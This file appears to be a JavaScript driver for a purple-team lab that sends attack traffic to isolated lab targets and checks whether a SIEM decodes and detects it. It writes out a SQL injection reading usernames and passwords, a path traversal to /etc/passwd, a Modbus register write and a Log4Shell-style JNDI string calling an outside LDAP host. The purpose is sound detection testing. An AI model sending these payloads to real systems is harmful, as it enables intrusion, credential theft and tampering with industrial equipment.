// Copyright (c) 2026 TUM Trust Security. All rights reserved.
// Copyright (c) 2026 Pasit Boonpanase and Patchanon Wongtangton. All rights reserved.
// Licensed under the GNU Affero General Public License v3.0 (AGPL-3.0-or-later). See LICENSE in the project root for license information.

// Purple exercise driver, in two phases (run-lab.sh runs both):
//   attack  - sends attack-shaped traffic to the lab targets: raw HTTP to nginx, a Modbus write to the OT honeypot.
//   replay  - reads the targets' own log lines from stdin, adds PHP-FPM and Spring Boot lines in their native formats,
//             and sends them through the SIEM's raw-log decoders (/api/decoders/ingest), as a collector would.
// Every line carries "[SYNTHETIC] exercise=<id>", so it can never be mistaken for real traffic, and source addresses
// come from the documentation ranges (RFC 5737). Exit code 0 only when every line is decoded by the expected decoder,
// ingested, and (unless it is OT telemetry, which goes to the OT store) queryable.
import net from 'node:net';
import { readFileSync } from 'node:fs';

const mode = process.argv[2] ?? 'attack';
// Intentional local/internal-network test fixture: SIEM_URL is supplied by docker-compose.yml on the isolated `lab` network (or localhost).
const base = process.env.SIEM_URL;
const exerciseId = process.env.PURPLE_EXERCISE_ID;
const tag = `[SYNTHETIC] exercise=${exerciseId}`;
if (!base || !exerciseId) {
  console.error('SIEM_URL and PURPLE_EXERCISE_ID are required (run-lab.sh / docker-compose.yml sets them).');
  process.exit(2);
}

// Raw HTTP: fetch() would normalize "../" away before nginx ever saw it.
function rawHttp(host, path) {
  return new Promise((resolve, reject) => {
    const socket = net.connect(80, host, () => {
      socket.end(`GET ${path} HTTP/1.1\r\nHost: shop.lab\r\nUser-Agent: ${tag}\r\nConnection: close\r\n\r\n`);
    });
    socket.on('data', () => {});
    socket.on('end', resolve);
    socket.on('error', reject);
  });
}

// Modbus/TCP "write multiple registers" (function 16): register 40001 := 9999.
function modbusWrite(host) {
  const frame = Buffer.from([0, 1, 0, 0, 0, 9, 1, 16, 0, 0, 0, 1, 2, 0x27, 0x0f]);
  return new Promise((resolve, reject) => {
    const socket = net.connect(502, host, () => socket.write(frame));
    socket.on('data', () => socket.end());
    socket.on('end', resolve);
    socket.on('error', reject);
  });
}

if (mode === 'attack') {
  const nginx = process.env.NGINX_HOST ?? 'nginx';
  // The exercise id also rides in the query: nginx rejects "../" above the root (400) before reading headers.
  await rawHttp(nginx, `/shop/item?id=1'%20UNION%20SELECT%20username,password%20FROM%20users--&purple=${exerciseId}`);
  await rawHttp(nginx, `/static/../../../../etc/passwd?purple=${exerciseId}`);
  await modbusWrite(process.env.OT_HONEYPOT_HOST ?? 'ot-honeypot');
  console.log(JSON.stringify({ exerciseId, attacks: 3 }));
  process.exit(0);
}

// --- replay ---------------------------------------------------------------------------------------------------
async function call(path, init = {}, token) {
  const res = await fetch(`${base}${path}`, {
    ...init,
    headers: { 'Content-Type': 'application/json', ...(token ? { Authorization: `Bearer ${token}` } : {}) },
  });
  if (!res.ok) throw new Error(`${init.method ?? 'GET'} ${path} -> ${res.status} ${await res.text()}`);
  return res.json();
}

const stamp = new Date().toISOString().replace('T', ' ').replace('Z', '').slice(0, 23);
const targetLines = readFileSync(0, 'utf8').split('\n').map((l) => l.trim())
  // nginx access-log lines and honeypot records; nginx's error log (404 "open() failed" lines) has no decoder here.
  .filter((l) => l.includes(exerciseId) && (l.startsWith('{') || /^\S+ \S+ \S+ \[[^\]]+\] "/.test(l)));
const lines = [
  ...targetLines.map((raw) => ({ raw, scenario: raw.startsWith('{') ? 'ot-modbus-write' : raw.includes('UNION') ? 'nginx-sqli' : 'nginx-traversal' })),
  { raw: `[02-Dec-2026 10:00:00 UTC] PHP Fatal error:  Uncaught Error: Call to undefined function system() in /var/www/html/uploads/avatar.php:3 ${tag}`, scenario: 'php-webshell' },
  { raw: `${stamp} ERROR 1234 --- [nio-8080-exec-1] c.e.search.Api : lookup failed for \${jndi:ldap://203.0.113.50/a} ${tag}`, scenario: 'java-jndi' },
];
const expected = {
  'nginx-sqli': 'NginxAccessLogDecoder', 'nginx-traversal': 'NginxAccessLogDecoder', 'ot-modbus-write': 'OtProtocolLogDecoder',
  'php-webshell': 'PhpFpmErrorLogDecoder', 'java-jndi': 'JavaSpringLogDecoder',
};

const password = process.env.SIEM_PASSWORD;
const { token } = await call('/api/auth/login', { method: 'POST', body: JSON.stringify({ username: 'admin', password }) });
const res = await call('/api/decoders/ingest', { method: 'POST', body: JSON.stringify({ rawLogs: lines.map((l) => l.raw), sourceHint: 'purple-lab' }) }, token);

const events = res.results.map((r) => {
  const { scenario } = lines[r.index];
  return {
    scenario,
    decoder: r.decoderName,
    expectedDecoder: expected[scenario],
    eventName: r.eventName,
    logId: r.ingestion?.logId,
    sigmaMatches: r.ingestion?.sigmaMatchesCount ?? 0,
    telemetry: (r.ingestion?.severityBand ?? '').startsWith('Telemetry'),
  };
});

// The query store is fed asynchronously from the ledger: give it a short catch-up window. Looked up by log id,
// because a decoder may keep a normalized payload rather than the raw line.
const want = new Set(events.filter((e) => e.logId && !e.telemetry).map((e) => e.logId));
const found = new Set();
for (const deadline = Date.now() + 60_000; Date.now() < deadline && found.size < want.size; ) {
  for (const id of [...want].filter((x) => !found.has(x))) {
    const q = await call(`/api/logs/query?query=${encodeURIComponent(`logid:${id}`)}&limit=5`, {}, token);
    if ((q.items ?? []).some((i) => i.logId === id)) found.add(id);
  }
  if (found.size < want.size) await new Promise((r) => setTimeout(r, 2000));
}

const problems = [];
if (targetLines.length !== 3) problems.push(`expected 3 target log lines (2 nginx, 1 honeypot), got ${targetLines.length}`);
for (const e of events) {
  if (e.decoder !== e.expectedDecoder) problems.push(`${e.scenario}: decoded by ${e.decoder}, expected ${e.expectedDecoder}`);
  if (!e.logId) problems.push(`${e.scenario}: not ingested`);
  if (e.logId && !e.telemetry && !found.has(e.logId)) problems.push(`${e.scenario}: not queryable`);
}

console.log(JSON.stringify({
  exerciseId,
  lines: events.length,
  detected: events.filter((e) => e.sigmaMatches > 0).map((e) => e.scenario),
  undetected: events.filter((e) => e.sigmaMatches === 0).map((e) => e.scenario),
  problems,
  events,
}, null, 2));
process.exit(problems.length === 0 ? 0 : 1);
